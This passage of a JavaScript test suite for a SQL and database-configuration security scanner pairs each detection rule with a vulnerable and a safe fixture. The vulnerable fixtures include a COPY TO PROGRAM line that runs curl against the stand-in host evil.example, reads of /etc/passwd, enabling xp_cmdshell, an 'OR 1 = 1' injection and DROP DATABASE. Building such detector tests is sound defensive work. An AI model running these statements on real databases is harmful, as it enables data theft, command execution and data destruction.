/*
 * Copyright (c) 2026 DARK IBRAHIM. All rights reserved.
 * Project: SafePhone BD.
 * License: Proprietary - See LICENSE.
 * Unauthorized redistribution and commercial use are prohibited.
 */

// Phase 54 — Professional SQL & Database Security Analyzer
// tests. Every rule gets a positive fixture (must flag) and
// a safe fixture (must NOT flag that rule). Fixtures are
// analyzed statically only: scanned SQL is never executed,
// no database is connected to, migration/backup scripts
// never run and dumps are never restored.
import { readFileSync } from "node:fs";
import {
  SQL_RULES, SQL_RULE_MAP, ORM_AUDIT, parseSql, analyzeSql,
  analyzeSqlSpecs, analyzeSqlConfigSpecs, analyzeSqlProject,
  correlateDatabaseFindings, detectSqlDialect,
  isSqlSourceFile, isSqlConfigFile, isSqlMigrationFile,
  sqlVersionAffected, sqlReportJson, sqlReportSarif,
  sqlReportCsv, sqlReportHtml, sqlReportPdf, benchmarkSql,
  sqlRedact,
} from "./dist/sql.js";
import {
  analyzeSource, analyzeProject, ANALYZER_REGISTRY,
  detectLanguage,
} from "./dist/source.js";
import { builtinRuleCatalog } from "./dist/research.js";
import { UI2 } from "./dist/i18n-ui.js";

let pass = 0;
let fail = 0;
const failures = [];
function check(name, condition, detail = "") {
  if (condition) { pass++; }
  else { fail++; failures.push(`${name}${detail ? ` — ${detail}` : ""}`); }
}
const ids = (code, name = "input.sql", options) =>
  analyzeSql(code, name, options).findings.map((f) => f.ruleId);
const cfgIds = (files, options) =>
  analyzeSqlConfigSpecs(files, options).map((f) => f.ruleId);
const projIds = (files, options) =>
  analyzeSqlProject(files, options).findings.map((f) => f.ruleId);
const F = (filename, code) => ({ filename, code });

/* ---- per-rule SQL fixtures: [rule, vulnerable, safe] ---- */
const SQL_FIXTURES = [
  ["SRC-001",
    "SET @api_key = 'sk-live-9f27c1d4e5a6';",
    "SET @api_key = @vault_key;"],
  ["SRC-002",
    "-- leaked key AKIAIOSFODNN7EXAMPLE\nSELECT 1;",
    "-- public identifier label\nSELECT 1;"],
  ["SRC-040",
    "DROP TABLE users;",
    "SELECT id FROM users WHERE id = 1;"],
  ["SRC-041",
    "GRANT ALL PRIVILEGES ON app.* TO 'app'@'10.0.0.5';",
    "GRANT SELECT ON app.users TO 'app'@'10.0.0.5';"],
  ["SRC-042",
    "SELECT id FROM users WHERE name = 'x' OR 1 = 1;",
    "SELECT id FROM users WHERE name = $1;"],
  ["SRC-043",
    "DELETE FROM sessions;",
    "DELETE FROM sessions WHERE expires_at < now();"],
  ["SQL-101",
    "CREATE FUNCTION f(t text) RETURNS void AS $$ BEGIN EXECUTE 'SELECT * FROM users WHERE name = ''' || t || ''''; END; $$ LANGUAGE plpgsql;",
    "CREATE FUNCTION f(t text) RETURNS void AS $$ BEGIN EXECUTE 'SELECT id FROM users WHERE name = $1' USING t; END; $$ LANGUAGE plpgsql;"],
  ["SQL-102",
    "SET @q = CONCAT('SELECT * FROM users WHERE id = ', @id);\nPREPARE stmt FROM @q;",
    "PREPARE stmt FROM 'SELECT id FROM users WHERE id = ?';"],
  ["SQL-103",
    "EXEC sp_executesql N'SELECT * FROM users WHERE id = ' + @id;",
    "EXEC sp_executesql N'SELECT id FROM users WHERE id = @id', N'@id int', @id = 5;"],
  ["SQL-104",
    "BEGIN EXECUTE IMMEDIATE 'DROP TABLE ' || tname; END;",
    "BEGIN EXECUTE IMMEDIATE 'SELECT name FROM users WHERE id = :1' USING uid; END;"],
  ["SQL-105",
    "SET @query = CONCAT('SELECT * FROM users WHERE name = ', @name);",
    "SET @query = 'SELECT id FROM users WHERE id = ?';"],
  ["SQL-106",
    "EXEC sp_configure 'xp_cmdshell', 1;\nRECONFIGURE;",
    "EXEC sp_configure 'xp_cmdshell', 0;\nRECONFIGURE;"],
  ["SQL-107",
    "SELECT LOAD_FILE('/etc/passwd');",
    "SELECT id, name FROM users WHERE id = ?;"],
  ["SQL-108",
    "SELECT id, email FROM users INTO OUTFILE '/tmp/users.csv';",
    "SELECT id, email FROM users WHERE id = ?;"],
  ["SQL-109",
    "COPY users TO PROGRAM 'curl http://evil.example/x';",
    "COPY users TO STDOUT;"],
  ["SQL-110",
    "SELECT pg_read_file('/etc/passwd');",
    "SELECT pg_size_pretty(pg_database_size('app'));"],
  ["SQL-111",
    "BEGIN UTL_FILE.PUT_LINE(handle, 'data'); END;",
    "BEGIN DBMS_OUTPUT.PUT_LINE('hello'); END;"],
  ["SQL-112",
    "ATTACH DATABASE '/var/www/app.db' AS other;",
    "SELECT id FROM users WHERE id = ?1;"],
  ["SQL-113",
    "PRAGMA writable_schema = ON;",
    "PRAGMA writable_schema = OFF;"],
  ["SQL-114",
    "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE imports;",
    "INSERT INTO imports (id) VALUES (?);"],
  ["SQL-115",
    "SELECT id FROM users WHERE password = 'hunter2secret';",
    "SELECT id FROM users WHERE password_hash = $1;"],
  ["SQL-116",
    "SELECT * FROM users;",
    "SELECT id, name FROM users;"],
  ["SQL-117",
    "CREATE TABLE accounts (id int, password text, credit_card varchar(32));",
    "CREATE TABLE accounts (id int, password_hash text, card_last4 varchar(4));"],
  ["SQL-118",
    "CREATE TEMP TABLE tmp_users (id int, password text);",
    "CREATE TEMP TABLE tmp_ids (id int) ON COMMIT DROP;"],
  ["SQL-119",
    "CREATE FUNCTION f() RETURNS void AS $$ BEGIN END; $$ LANGUAGE plpgsql SECURITY DEFINER;",
    "CREATE FUNCTION f() RETURNS void AS $$ BEGIN END; $$ LANGUAGE plpgsql SECURITY DEFINER SET search_path = pg_catalog, public;"],
  ["SQL-120",
    "CREATE USER app WITH PASSWORD 'Str0ng!Passw0rd';",
    "CREATE ROLE app LOGIN;"],
  ["SQL-121",
    "ALTER USER app SUPERUSER;",
    "ALTER USER app NOSUPERUSER;"],
  ["SQL-122",
    "GRANT SELECT ON users TO app WITH GRANT OPTION;",
    "GRANT SELECT ON users TO app;"],
  ["SQL-123",
    "GRANT INSERT ON users TO PUBLIC;",
    "GRANT SELECT ON public_status TO PUBLIC;"],
  ["SQL-124",
    "GRANT SUPER ON *.* TO 'app'@'10.0.0.5';",
    "GRANT SELECT ON app.users TO 'app'@'10.0.0.5';"],
  ["SQL-125",
    "ALTER SERVER ROLE sysadmin ADD MEMBER app;",
    "ALTER ROLE db_datareader ADD MEMBER app;"],
  ["SQL-126",
    "GRANT DBA TO app;",
    "GRANT CREATE SESSION TO app;"],
  ["SQL-127",
    "GRANT CREATE ON SCHEMA public TO PUBLIC;",
    "GRANT USAGE ON SCHEMA public TO PUBLIC;"],
  ["SQL-128",
    "ALTER TABLE users OWNER TO postgres;",
    "ALTER TABLE users OWNER TO app_owner;"],
  ["SQL-129",
    "ALTER TABLE tenants DISABLE ROW LEVEL SECURITY;",
    "ALTER TABLE tenants ENABLE ROW LEVEL SECURITY;\nCREATE POLICY tenant_isolation ON tenants USING (tenant_id = current_setting('app.tenant')::int);"],
  ["SQL-130",
    "UPDATE users SET password = MD5('secret123') WHERE id = 1;",
    "UPDATE users SET password_hash = $1 WHERE id = $2;"],
  ["SQL-131",
    "UPDATE users SET reset_token = RAND() WHERE id = 1;",
    "UPDATE users SET reset_token = $1 WHERE id = $2;"],
  ["SQL-132",
    "SELECT SLEEP(5);",
    "SELECT id FROM users WHERE id = ?;"],
  ["SQL-133",
    "CREATE FUNCTION f(c text) RETURNS SETOF users AS $$ BEGIN RETURN QUERY EXECUTE 'SELECT * FROM users ORDER BY ' || c; END; $$ LANGUAGE plpgsql;",
    "CREATE FUNCTION f(c text) RETURNS SETOF users AS $$ BEGIN RETURN QUERY EXECUTE format('SELECT id FROM users ORDER BY %I', c); END; $$ LANGUAGE plpgsql;"],
  ["SQL-134",
    "CREATE VIEW user_export AS SELECT id, password FROM users;",
    "CREATE VIEW user_export AS SELECT id, name FROM users;"],
  ["SQL-135",
    "CREATE DEFINER = 'root'@'%' SQL SECURITY DEFINER VIEW v AS SELECT id FROM users;",
    "CREATE DEFINER = 'app'@'localhost' SQL SECURITY INVOKER VIEW v AS SELECT id FROM users;"],
  ["SQL-136",
    "CREATE USER 'app'@'%' IDENTIFIED BY 'Str0ng!Passw0rd';",
    "CREATE USER 'app'@'10.0.0.5' IDENTIFIED WITH caching_sha2_password BY 'Str0ng!Passw0rd';"],
  ["SQL-137",
    "ALTER LOGIN sa WITH PASSWORD = 'Str0ng!Passw0rd';\nALTER LOGIN sa ENABLE;",
    "ALTER LOGIN app WITH PASSWORD = 'Str0ng!Passw0rd';"],
  ["SQL-138",
    "ALTER USER app ACCOUNT UNLOCK;",
    "ALTER USER app ACCOUNT LOCK;"],
  ["SQL-139",
    "SELECT crypt('secret123', gen_salt('md5'));",
    "SELECT crypt($1, gen_salt('bf', 12));"],
  ["SQL-140",
    "SELECT AES_ENCRYPT('data', 'hardcoded-key-123');",
    "SELECT AES_ENCRYPT('data', @vault_key);"],
  ["SQL-141",
    "INSERT INTO users (name, password) VALUES ('admin', 'plaintext123');",
    "INSERT INTO users (name, password_hash) VALUES ('admin', $1);"],
  ["SQL-142",
    "DROP DATABASE production;",
    "DROP TABLE IF EXISTS tmp_import;"],
  ["SQL-143",
    "ALTER TABLE users DROP COLUMN legacy_flag;",
    "ALTER TABLE users ADD COLUMN nickname text;"],
  ["SQL-144",
    "DELETE FROM users WHERE 1 = 1;",
    "DELETE FROM users WHERE id = $1;"],
  ["SQL-145",
    "CREATE EXTENSION plpython3u;",
    "CREATE EXTENSION pgcrypto;"],
  ["SQL-146",
    "ALTER SYSTEM SET ssl = off;",
    "ALTER SYSTEM SET ssl = on;"],
  ["SQL-147",
    "SET GLOBAL sql_mode = '';",
    "SET GLOBAL sql_mode = 'STRICT_TRANS_TABLES';"],
  ["SQL-148",
    "CREATE USER app WITH PASSWORD '';",
    "CREATE USER app WITH PASSWORD 'Str0ng!Passw0rd';"],
  ["SQL-149",
    "CREATE PROFILE weak LIMIT PASSWORD_LIFE_TIME UNLIMITED FAILED_LOGIN_ATTEMPTS UNLIMITED;",
    "CREATE PROFILE strong LIMIT PASSWORD_LIFE_TIME 90 FAILED_LOGIN_ATTEMPTS 5;"],
  ["SQL-150",
    "CREATE LOGIN app WITH PASSWORD = 'Str0ng!Passw0rd', CHECK_POLICY = OFF;",
    "CREATE LOGIN app WITH PASSWORD = 'Str0ng!Passw0rd', CHECK_POLICY = ON;"],
  ["SQL-151",
    "SET password_encryption = 'md5';",
    "SET password_encryption = 'scram-sha-256';"],
  ["SQL-152",
    "PRAGMA journal_mode = OFF;",
    "PRAGMA journal_mode = WAL;"],
  ["SQL-153",
    "FROBNICATE THE WIDGETS;",
    "SELECT 1;"],
  ["SQL-154",
    "GRANT UPDATE ON audit_log TO app;",
    "GRANT SELECT ON audit_log TO app;"],
  ["SQL-155",
    "ALTER TABLE users DISABLE TRIGGER ALL;",
    "ALTER TABLE users ENABLE TRIGGER ALL;"],
  ["SQL-156",
    "SET row_security = off;",
    "SET row_security = on;"],
  ["SQL-157",
    "CREATE PROCEDURE dbo.p WITH EXECUTE AS OWNER AS SELECT 1;",
    "CREATE PROCEDURE dbo.p WITH EXECUTE AS CALLER AS SELECT 1;"],
  ["SQL-158",
    "GRANT EXECUTE ON UTL_FILE TO PUBLIC;",
    "GRANT EXECUTE ON app_pkg TO app_role;"],
  ["SQL-159",
    "CREATE USER MAPPING FOR app SERVER ext OPTIONS (user 'app', password 'secret123');",
    "CREATE USER MAPPING FOR app SERVER ext OPTIONS (user 'app');"],
  ["SQL-160",
    "SELECT dblink('host=db.example user=app password=secret123', 'SELECT 1');",
    "SELECT dblink('host=db.example user=app', 'SELECT 1');"],
];
let sqlPos = 0;
let sqlSafe = 0;
for (const [rule, vuln, safe] of SQL_FIXTURES) {
  const v = ids(vuln);
  const s = ids(safe);
  if (v.includes(rule)) sqlPos++;
  if (!s.includes(rule)) sqlSafe++;
  check(`sql fixture ${rule} positive`, v.includes(rule),
    `got [${v.join(",")}]`);
  check(`sql fixture ${rule} safe`, !s.includes(rule),
    `got [${s.join(",")}]`);
}

/* ---- per-rule config fixtures: [rule, vulnFile, safeFile] ---- */
const PG_CONF = "postgresql.conf";
const PG_HBA = "pg_hba.conf";
const MY_CNF = "my.cnf";
const COMPOSE = "docker-compose.yml";
const COMPOSE_DB =
  "services:\n  db:\n    image: postgres:16.4\n";
const K8S_SECRET =
  "apiVersion: v1\nkind: Secret\nmetadata:\n  name: db-secret\n";
const CONFIG_FIXTURES = [
  ["DBCFG-201",
    F(PG_CONF, "listen_addresses = '*'\n"),
    F(PG_CONF, "listen_addresses = 'localhost'\n")],
  ["DBCFG-202",
    F(PG_CONF, "ssl = off\n"),
    F(PG_CONF, "ssl = on\n")],
  ["DBCFG-203",
    F(PG_CONF, "password_encryption = md5\n"),
    F(PG_CONF, "password_encryption = scram-sha-256\n")],
  ["DBCFG-204",
    F(PG_CONF, "log_statement = 'all'\n"),
    F(PG_CONF, "log_statement = 'ddl'\n")],
  ["DBCFG-205",
    F(PG_HBA, "host all all 10.0.0.0/8 trust\n"),
    F(PG_HBA, "hostssl all app 10.0.0.0/8 scram-sha-256\n")],
  ["DBCFG-206",
    F(PG_HBA, "host all app 0.0.0.0/0 scram-sha-256\n"),
    F(PG_HBA, "hostssl all app 10.0.0.0/8 scram-sha-256\n")],
  ["DBCFG-207",
    F(PG_HBA, "host all app 10.0.0.0/8 md5\n"),
    F(PG_HBA, "hostssl all app 10.0.0.0/8 scram-sha-256\n")],
  ["DBCFG-208",
    F(PG_HBA, "host all app 10.0.0.0/8 ident\n"),
    F(PG_HBA, "hostssl all app 10.0.0.0/8 scram-sha-256\n")],
  ["DBCFG-209",
    F(MY_CNF, "[mysqld]\nbind-address = 0.0.0.0\n"),
    F(MY_CNF, "[mysqld]\nbind-address = 127.0.0.1\n")],
  ["DBCFG-210",
    F(MY_CNF, "[mysqld]\nskip-grant-tables\n"),
    F(MY_CNF, "[mysqld]\nskip-name-resolve\n")],
  ["DBCFG-211",
    F(MY_CNF, "[mysqld]\nsecure_file_priv = \"\"\n"),
    F(MY_CNF, "[mysqld]\nsecure_file_priv = /var/lib/mysql-files\n")],
  ["DBCFG-212",
    F(MY_CNF, "[mysqld]\nlocal_infile = 1\n"),
    F(MY_CNF, "[mysqld]\nlocal_infile = 0\n")],
  ["DBCFG-213",
    F(MY_CNF, "[mysqld]\nrequire_secure_transport = OFF\n"),
    F(MY_CNF, "[mysqld]\nrequire_secure_transport = ON\n")],
  ["DBCFG-214",
    F(MY_CNF, "[mysqld]\ngeneral_log = 1\n"),
    F(MY_CNF, "[mysqld]\ngeneral_log = 0\n")],
  ["DBCFG-215",
    F(MY_CNF, "[mysqld]\ndefault_authentication_plugin = mysql_native_password\n"),
    F(MY_CNF, "[mysqld]\ndefault_authentication_plugin = caching_sha2_password\n")],
  ["DBCFG-216",
    F("appsettings.json",
      '{"ConnectionStrings":{"Default":"Server=db.example;Database=app;User Id=app;Password=Str0ngPass123;Encrypt=true"}}\n'),
    F("appsettings.json",
      '{"ConnectionStrings":{"Default":"Server=db.example;Database=app;User Id=app;Encrypt=true"}}\n')],
  ["DBCFG-217",
    F("appsettings.json",
      '{"ConnectionStrings":{"Default":"Server=db.example;Database=app;User Id=app;TrustServerCertificate=true"}}\n'),
    F("appsettings.json",
      '{"ConnectionStrings":{"Default":"Server=db.example;Database=app;User Id=app;Encrypt=true;TrustServerCertificate=false"}}\n')],
  ["DBCFG-218",
    F(".env",
      "DATABASE_URL=postgres://postgres:Str0ngPass123@db.example:5432/app\n"),
    F(".env",
      "DATABASE_URL=postgres://app_user:${DB_PASSWORD}@db.example:5432/app\n")],
  ["DBCFG-219",
    F("hibernate.cfg.xml",
      '<property name="hibernate.hbm2ddl.auto">create-drop</property>\n'),
    F("hibernate.cfg.xml",
      '<property name="hibernate.hbm2ddl.auto">validate</property>\n')],
  ["DBCFG-220",
    F("hibernate.properties", "hibernate.show_sql=true\n"),
    F("hibernate.properties", "hibernate.show_sql=false\n")],
  ["DBCFG-221",
    F("settings.py",
      "DATABASES = {'default': {\n  'ENGINE': 'django.db.backends.postgresql',\n  'PASSWORD': 'Str0ngPass123',\n}}\n"),
    F("settings.py",
      "import os\nDATABASES = {'default': {\n  'ENGINE': 'django.db.backends.postgresql',\n  'PASSWORD': os.environ['DB_PASSWORD'],\n}}\n")],
  ["DBCFG-222",
    F(".env", "DB_PASSWORD=Str0ngPass123\n"),
    F(".env", "# DB_PASSWORD injected by secret manager\n")],
  ["DBCFG-223",
    F("database.yml",
      "production:\n  adapter: postgresql\n  password: Str0ngPass123\n"),
    F("database.yml",
      "production:\n  adapter: postgresql\n  password: <%= ENV['DB_PASSWORD'] %>\n")],
  ["DBCFG-224",
    F("schema.prisma",
      'datasource db {\n  provider = "postgresql"\n  url = "postgresql://app:Str0ngPass123@db.example:5432/app"\n}\n'),
    F("schema.prisma",
      'datasource db {\n  provider = "postgresql"\n  url = env("DATABASE_URL")\n}\n')],
  ["DBCFG-225",
    F("ormconfig.ts",
      "import { DataSource } from 'typeorm';\nexport const opts = { type: 'postgres', synchronize: true };\n"),
    F("ormconfig.ts",
      "import { DataSource } from 'typeorm';\nexport const opts = { type: 'postgres', synchronize: false };\n")],
  ["DBCFG-226",
    F("sequelize.config.js",
      "module.exports = { dialectOptions: { ssl: { rejectUnauthorized: false } } };\n"),
    F("sequelize.config.js",
      "module.exports = { dialectOptions: { ssl: { rejectUnauthorized: true } } };\n")],
  ["DBCFG-227",
    F(COMPOSE, COMPOSE_DB + "    ports:\n      - \"5432:5432\"\n"),
    F(COMPOSE, COMPOSE_DB + "    ports:\n      - \"127.0.0.1:5432:5432\"\n")],
  ["DBCFG-228",
    F(COMPOSE, COMPOSE_DB +
      "    environment:\n      POSTGRES_PASSWORD: Str0ngPass123\n"),
    F(COMPOSE, COMPOSE_DB +
      "    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD}\n")],
  ["DBCFG-229",
    F(COMPOSE, COMPOSE_DB + "    privileged: true\n"),
    F(COMPOSE, COMPOSE_DB + "    restart: unless-stopped\n")],
  ["DBCFG-230",
    F(COMPOSE, "services:\n  db:\n    image: postgres:latest\n"),
    F(COMPOSE, COMPOSE_DB)],
  ["DBCFG-231",
    F("k8s/secret.yaml", K8S_SECRET +
      "stringData:\n  password: Str0ngPass123\n"),
    F("k8s/secret.yaml", K8S_SECRET +
      "# created out-of-band; value not committed\ndata:\n  password: UkVEQUNURUQ=\n")],
  ["DBCFG-232",
    F("k8s/db-service.yaml",
      "apiVersion: v1\nkind: Service\nmetadata:\n  name: postgres-db\nspec:\n  type: LoadBalancer\n  ports:\n    - port: 5432\n"),
    F("k8s/db-service.yaml",
      "apiVersion: v1\nkind: Service\nmetadata:\n  name: postgres-db\nspec:\n  type: ClusterIP\n  ports:\n    - port: 5432\n")],
  ["DBCFG-233",
    F("k8s/app.yaml",
      "apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: app\nspec:\n  template:\n    spec:\n      containers:\n        - name: app\n          env:\n            - name: DB_PASSWORD\n              value: Str0ngPass123\n"),
    F("k8s/app.yaml",
      "apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: app\nspec:\n  template:\n    spec:\n      containers:\n        - name: app\n          env:\n            - name: DB_PASSWORD\n              valueFrom:\n                secretKeyRef:\n                  name: db-secret\n                  key: password\n")],
  ["DBCFG-234",
    F("k8s/db.yaml",
      "apiVersion: apps/v1\nkind: StatefulSet\nmetadata:\n  name: postgres\nspec:\n  template:\n    spec:\n      containers:\n        - name: postgres\n          image: postgres:16.4\n          securityContext:\n            privileged: true\n"),
    F("k8s/db.yaml",
      "apiVersion: apps/v1\nkind: StatefulSet\nmetadata:\n  name: postgres\nspec:\n  template:\n    spec:\n      containers:\n        - name: postgres\n          image: postgres:16.4\n          securityContext:\n            runAsUser: 999\n")],
  ["DBCFG-235",
    F(".env", "DATABASE_URL=sqlite:////var/www/html/public/app.db\n"),
    F(".env", "DATABASE_URL=sqlite:////var/lib/app/app.db\n")],
  ["DBCFG-236",
    F(".env", "MONGO_URL=mongodb://db.example:27017/app\n"),
    F(".env",
      "MONGO_URL=mongodb://app:${MONGO_PASSWORD}@db.example:27017/app\n")],
  ["DBCFG-237",
    F(".env", "BACKUP_DIR=/var/www/html/public/backups\n"),
    F(".env", "BACKUP_DIR=/var/backups/app\n")],
  ["DBCFG-238",
    F(COMPOSE, COMPOSE_DB +
      "    environment:\n      - DB_PASSWORD=${DB_PASSWORD:-fallback123}\n"),
    F(COMPOSE, COMPOSE_DB +
      "    environment:\n      - DB_PASSWORD=${DB_PASSWORD:?required}\n")],
  ["DBCFG-239",
    F("database.conf", "[sqlite]\njournal_mode = OFF\n"),
    F("database.conf", "[sqlite]\njournal_mode = WAL\n")],
];
let cfgPos = 0;
let cfgSafe = 0;
for (const [rule, vuln, safe] of CONFIG_FIXTURES) {
  const v = cfgIds([vuln]);
  const s = cfgIds([safe]);
  if (v.includes(rule)) cfgPos++;
  if (!s.includes(rule)) cfgSafe++;
  check(`config fixture ${rule} positive`, v.includes(rule),
    `got [${v.join(",")}]`);
  check(`config fixture ${rule} safe`, !s.includes(rule),
    `got [${s.join(",")}]`);
}

/* ---- per-rule migration/backup fixtures (project route) ---- */
const MIG = "db/migrate/V3__change.sql";
const SAFE_BACKUP =
  "#!/bin/sh\npg_dump -U backup_ro app | gpg -e -r backup@example.com > /var/backups/app.sql.gpg\nfind /var/backups -mtime +30 -delete\n";
const MIG_FIXTURES = [
  ["MIG-301",
    [F(MIG, "ALTER TABLE users DROP COLUMN legacy_flag;\n")],
    [F(MIG, "ALTER TABLE users ADD COLUMN nickname text;\n")]],
  ["MIG-302",
    [F(MIG, "DROP TABLE old_users;\n")],
    [F(MIG, "CREATE TABLE new_users (id int);\n")]],
  ["MIG-303",
    [F(MIG, "TRUNCATE TABLE sessions;\n")],
    [F(MIG, "DELETE FROM sessions WHERE expires_at < now();\n")]],
  ["MIG-304",
    [F(MIG, "DELETE FROM users;\n")],
    [F(MIG, "DELETE FROM users WHERE id = 42;\n")]],
  ["MIG-305",
    [F("db/migrate/20240101000000_backfill.rb",
      "class Backfill < ActiveRecord::Migration[7.1]\n  def up\n    execute \"UPDATE users SET name = '#{name}' WHERE id = 1\"\n  end\nend\n")],
    [F("db/migrate/20240101000000_backfill.rb",
      "class Backfill < ActiveRecord::Migration[7.1]\n  def up\n    execute \"UPDATE users SET name = 'static' WHERE id = 1\"\n  end\nend\n")]],
  ["MIG-306",
    [F("db/migrate/20240101000000_drop_legacy.rb",
      "class DropLegacy < ActiveRecord::Migration[7.1]\n  def change\n    drop_table :legacy\n  end\nend\n")],
    [F("db/migrate/20240101000000_drop_legacy.rb",
      "class DropLegacy < ActiveRecord::Migration[7.1]\n  def up\n    drop_table :legacy\n  end\n  def down\n    create_table :legacy\n  end\nend\n")]],
  ["MIG-307",
    [F("backup.sh",
      "#!/bin/sh\nmysqldump -u backup -pStr0ngPass123 app > /var/backups/app.sql\nfind /var/backups -mtime +30 -delete\n")],
    [F("backup.sh", SAFE_BACKUP)]],
  ["MIG-308",
    [F("backup.sh",
      "#!/bin/sh\npg_dump -U backup_ro app | gpg -e -r backup@example.com > /var/www/html/public/dump.sql.gpg\nfind /var/backups -mtime +30 -delete\n")],
    [F("backup.sh", SAFE_BACKUP)]],
  ["MIG-309",
    [F("backup.sh",
      "#!/bin/sh\npg_dump -U backup_ro app > /var/backups/app.sql\nfind /var/backups -mtime +30 -delete\n")],
    [F("backup.sh", SAFE_BACKUP)]],
  ["MIG-310",
    [F("dump.sql",
      "-- MySQL dump 10.13\nINSERT INTO users (id, password) VALUES (1, 'plaintext123');\n")],
    [F("dump.sql",
      "-- MySQL dump 10.13\nINSERT INTO products (id, name) VALUES (1, 'widget');\n")]],
  ["MIG-311",
    [F("dump.sql",
      "-- MySQL dump 10.13\nINSERT INTO mysql.user (User, authentication_string) VALUES ('root', '*HASHVALUE');\n")],
    [F("dump.sql",
      "-- MySQL dump 10.13\nINSERT INTO products (id, name) VALUES (1, 'widget');\n")]],
  ["MIG-312",
    [F("backup.sh",
      "#!/bin/sh\npg_dump -U backup_ro app | gpg -e -r backup@example.com > /var/backups/app.sql.gpg\n")],
    [F("backup.sh", SAFE_BACKUP)]],
  ["MIG-313",
    [F(MIG,
      "SET FOREIGN_KEY_CHECKS = 0;\nUPDATE users SET flag = 1 WHERE id = 2;\n")],
    [F(MIG,
      "SET FOREIGN_KEY_CHECKS = 0;\nUPDATE users SET flag = 1 WHERE id = 2;\nSET FOREIGN_KEY_CHECKS = 1;\n")]],
  ["MIG-314",
    [F(MIG, "ALTER TABLE users ADD COLUMN password text;\n")],
    [F(MIG, "ALTER TABLE users ADD COLUMN password_hash text;\n")]],
  ["MIG-315",
    [F("backup.sh", SAFE_BACKUP +
      "chmod 644 /var/backups/app.sql.gpg\n")],
    [F("backup.sh", SAFE_BACKUP +
      "chmod 600 /var/backups/app.sql.gpg\n")]],
  ["MIG-316",
    [F("backup.sh",
      "#!/bin/sh\npg_dump -U postgres app | gpg -e -r backup@example.com > /var/backups/app.sql.gpg\nfind /var/backups -mtime +30 -delete\n")],
    [F("backup.sh", SAFE_BACKUP)]],
  ["MIG-317",
    [F(MIG, "ALTER TABLE tenants DISABLE ROW LEVEL SECURITY;\n")],
    [F(MIG,
      "ALTER TABLE tenants ENABLE ROW LEVEL SECURITY;\nCREATE POLICY tenant_isolation ON tenants USING (tenant_id = 1);\n")]],
  ["MIG-318",
    [F(MIG,
      "UPDATE users SET password = 'plaintext123' WHERE id = 1;\n")],
    [F(MIG,
      "UPDATE users SET password_hash = $1 WHERE id = 1;\n")]],
  ["MIG-319",
    [F("flyway.conf",
      "flyway.url=jdbc:postgresql://db.example/app\nflyway.password=Str0ngPass123\n")],
    [F("flyway.conf",
      "flyway.url=jdbc:postgresql://db.example/app\nflyway.password=${DB_PASSWORD}\n")]],
  ["MIG-320",
    [F("flyway.conf", "flyway.cleanDisabled=false\n")],
    [F("flyway.conf", "flyway.cleanDisabled=true\n")]],
];
let migPos = 0;
let migSafe = 0;
for (const [rule, vuln, safe] of MIG_FIXTURES) {
  const v = projIds(vuln);
  const s = projIds(safe);
  if (v.includes(rule)) migPos++;
  if (!s.includes(rule)) migSafe++;
  check(`migration fixture ${rule} positive`, v.includes(rule),
    `got [${v.join(",")}]`);
  check(`migration fixture ${rule} safe`, !s.includes(rule),
    `got [${s.join(",")}]`);
}

/* ---- registry completeness: every rule has a fixture ---- */
const fixtureRules = new Set([
  ...SQL_FIXTURES.map((f) => f[0]),
  ...CONFIG_FIXTURES.map((f) => f[0]),
  ...MIG_FIXTURES.map((f) => f[0]),
  "DBCFG-240", // imported-intel fixture below
]);
check("every SQL rule has positive+safe fixture",
  SQL_RULES.every((r) => fixtureRules.has(r.id)) &&
  fixtureRules.size === SQL_RULES.length,
  `${fixtureRules.size}/${SQL_RULES.length}`);
const cweCount = new Set(SQL_RULES.map((r) => r.cwe)).size;
const catCount = new Set(SQL_RULES.map((r) => r.category)).size;
check("rule metadata complete (BN+EN, CWE, remediation)",
  SQL_RULES.every((r) => r.name.bn && r.name.en &&
    r.description.bn && r.description.en &&
    /^CWE-\d+$/.test(r.cwe) && r.remediation.bn &&
    r.remediation.en && r.references.length > 0));

/* ---- dialect detection (fixture-verified subsets) ---- */
const DIALECTS = [
  ["postgresql",
    "INSERT INTO users (name) VALUES ($1) RETURNING id::text;\nSELECT id FROM users WHERE name ILIKE $2;"],
  ["mysql",
    "INSERT INTO `users` (`name`) VALUES (?) ON DUPLICATE KEY UPDATE `name` = VALUES(`name`);\nSELECT `id` FROM `users` LIMIT 0, 10;"],
  ["mariadb",
    "-- MariaDB 10.11 dump\nCREATE SEQUENCE seq_users START WITH 1;\nINSERT INTO users (id, name) VALUES (NEXT VALUE FOR seq_users, ?) RETURNING id INTO @new_id;"],
  ["sqlite",
    "PRAGMA foreign_keys = ON;\nCREATE TABLE t (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT) WITHOUT ROWID;\nSELECT id FROM t WHERE id = ?1;"],
  ["sqlserver",
    "SELECT TOP 10 [id], [name] FROM [dbo].[users] WHERE [id] = @id;\nGO\nSELECT @@VERSION;"],
  ["oracle",
    "SELECT employee_id, LEVEL FROM employees START WITH manager_id IS NULL CONNECT BY PRIOR employee_id = manager_id;\nSELECT name FROM users WHERE id = :user_id;\nSELECT SYSDATE FROM DUAL;"],
];
for (const [dialect, code] of DIALECTS) {
  const detected = detectSqlDialect(code, "input.sql");
  check(`dialect ${dialect} detected`,
    detected.dialect === dialect,
    `got ${detected.dialect} [${detected.evidence.join("; ")}]`);
  const unit = parseSql(code, "input.sql");
  check(`dialect ${dialect} parses to statements`,
    unit.statements.length > 0 && unit.declarations > 0,
    `stmts=${unit.statements.length} decl=${unit.declarations}`);
}

/* ---- parameterized forms must not flag dynamic-SQL rules ---- */
const DYNAMIC = ["SQL-101", "SQL-102", "SQL-103", "SQL-104",
  "SQL-105", "SQL-133", "SRC-042"];
const PARAMETERIZED = [
  "SELECT id FROM users WHERE id = $1;",
  "SELECT id FROM users WHERE id = ?;",
  "SELECT id FROM users WHERE id = ?1;",
  "SELECT id FROM users WHERE id = :user_id;",
  "SELECT id FROM users WHERE id = @user_id;",
  "EXEC sp_executesql N'SELECT id FROM users WHERE id = @id', N'@id int', @id = 5;",
  "CREATE FUNCTION f(t text) RETURNS void AS $$ BEGIN EXECUTE 'SELECT id FROM users WHERE name = $1' USING t; END; $$ LANGUAGE plpgsql;",
  "CREATE FUNCTION f(c text) RETURNS SETOF users AS $$ BEGIN RETURN QUERY EXECUTE format('SELECT id FROM users ORDER BY %I', c); END; $$ LANGUAGE plpgsql;",
